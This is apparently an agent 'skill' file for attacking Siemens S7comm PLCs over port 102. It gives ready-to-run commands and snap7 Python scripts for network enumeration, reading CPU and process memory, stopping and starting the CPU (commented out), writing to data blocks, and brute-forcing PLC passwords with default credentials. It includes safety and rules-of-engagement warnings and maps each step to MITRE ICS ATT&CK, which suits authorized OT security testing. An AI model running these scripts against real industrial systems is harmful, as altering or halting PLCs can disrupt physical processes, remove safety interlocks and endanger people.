---
name: ics-s7comm
description: "Siemens S7 protocol attack skill — S7comm/S7comm-Plus PLC enumeration, CPU info read, memory read/write, start/stop CPU, password brute-force."
metadata:
  subdomain: ics-ot
  tags: [s7comm, siemens, s7, plc, scada, ics, ot, port-102]
  mitre_ics_attack: [T0801, T0802, T0814, T0855, T0836, T0831, T0843, T0816, T0881]
---

# Siemens S7comm Attack

S7comm is Siemens' proprietary protocol for SIMATIC S7 PLCs, running over ISO-TSAP on **port 102/tcp**. S7comm (classic) has no authentication. S7comm-Plus (S7-1200/1500 firmware ≥4.0) adds session-based challenge-response, but older firmware and S7-300/400 remain wide open.

> **Safety Warning:** Stopping a PLC CPU or writing to memory on live equipment can cause immediate physical consequences. CPU STOP on a safety PLC can remove safety interlocks. ALWAYS confirm RoE explicitly authorizes S7 interactions.

## Common Ports
- **102/tcp** — ISO-TSAP (S7comm transport)

## Discovery & Enumeration

```bash
# Nmap S7 discovery
nmap -p 102 --open -sV --script=s7-info 10.0.0.0/24

# Detailed S7 info (module name, serial, firmware, plant ID)
nmap -p 102 --script=s7-info --script-args s7-info.timeout=5 TARGET_IP

# Metasploit S7 scanner
msfconsole -q -x "use auxiliary/scanner/scada/s7_enumerate; set RHOSTS 10.0.0.0/24; run; exit"

# Plcscan
plcscan -t TARGET_IP
```

## CPU Information Read (Low Risk)

```python
# snap7 — Read PLC identification
python3 -I -c '
import snap7

client = snap7.client.Client()
client.connect("TARGET_IP", 0, 1)  # IP, rack, slot

# Read PLC info
info = client.get_cpu_info()
print(f"Module Type:   {info.ModuleTypeName.decode()}")
print(f"Serial Number: {info.SerialNumber.decode()}")
print(f"Module Name:   {info.ModuleName.decode()}")
print(f"AS Name:       {info.ASName.decode()}")
print(f"Copyright:     {info.Copyright.decode()}")

# Read CPU state
state = client.get_cpu_state()
print(f"CPU State:     {state}")  # S7CpuStatusRun, S7CpuStatusStop, S7CpuStatusUnknown

# Read order code
order = client.get_order_code()
print(f"Order Code:    {order.OrderCode.decode()}")

# Read protection level
protection = client.get_protection()
print(f"Protection Level: {protection.sch_schal}")
print(f"Protection Mode:  {protection.sch_par}")

client.disconnect()
'
```

## Memory Read

```python
# Read data blocks, inputs, outputs, merkers, timers, counters
python3 -I -c '
import snap7
from snap7.util import get_bool, get_int, get_real

client = snap7.client.Client()
client.connect("TARGET_IP", 0, 1)

# Read Data Block 1, starting byte 0, length 100 bytes
db_data = client.db_read(1, 0, 100)
print(f"DB1[0:100] raw: {db_data.hex()}")

# Parse specific data types from DB
# get_bool(db_data, byte_index, bit_index)
# get_int(db_data, byte_index) — 16-bit signed
# get_real(db_data, byte_index) — 32-bit float

# Read Process Inputs (I area)
inputs = client.read_area(snap7.types.Areas.PE, 0, 0, 10)
print(f"Inputs[0:10]: {inputs.hex()}")

# Read Process Outputs (Q area)
outputs = client.read_area(snap7.types.Areas.PA, 0, 0, 10)
print(f"Outputs[0:10]: {outputs.hex()}")

# Read Merkers (M area — internal flags)
merkers = client.read_area(snap7.types.Areas.MK, 0, 0, 10)
print(f"Merkers[0:10]: {merkers.hex()}")

client.disconnect()
'
```

## CPU Start/Stop (CRITICAL RISK — Explicit RoE Required)

```python
# Stop PLC CPU — EXTREME CAUTION
python3 -I -c '
import snap7
client = snap7.client.Client()
client.connect("TARGET_IP", 0, 1)

state = client.get_cpu_state()
print(f"Current state: {state}")

# STOP the CPU — this halts all PLC program execution
# client.plc_stop()
# print("CPU STOPPED")

# START the CPU — resume execution
# client.plc_hot_start()
# print("CPU STARTED (hot)")

client.disconnect()
'
```

## Memory Write (HIGH RISK — RoE Required)

```python
# Write to data block
python3 -I -c '
import snap7
from snap7.util import set_int, set_real

client = snap7.client.Client()
client.connect("TARGET_IP", 0, 1)

# Read original value
original = client.db_read(1, 0, 4)
print(f"Original DB1[0:4]: {original.hex()}")

# Write new value (example: set integer at byte 0)
data = bytearray(2)
set_int(data, 0, 999)
client.db_write(1, 0, data)

# Verify
verify = client.db_read(1, 0, 2)
print(f"Written DB1[0:2]: {verify.hex()}")

# RESTORE
client.db_write(1, 0, original[:2])
print("Restored original value")

client.disconnect()
'
```

## Password Brute-Force (S7-300/400)

```python
# S7 password testing
python3 -I -c '
import snap7

passwords = ["", "00000000", "SIEMENS", "12345678", "admin", "SUNRISE"]
client = snap7.client.Client()
client.connect("TARGET_IP", 0, 1)

for pwd in passwords:
    try:
        client.set_session_password(pwd)
        print(f"[+] Password found: {pwd!r}")
        break
    except snap7.snap7exceptions.Snap7Exception:
        print(f"[-] Failed: {pwd!r}")

client.disconnect()
'
```

## MITRE ICS ATT&CK Mapping
- **T0801** — Monitor Process State
- **T0802** — Automated Collection
- **T0814** — Denial of Service (CPU stop)
- **T0855** — Unauthorized Command Message
- **T0836** — Modify Parameter (memory write)
- **T0831** — Manipulation of Control
- **T0843** — Program Download
- **T0816** — Device Restart/Shutdown (CPU stop/start)
- **T0881** — Service Stop
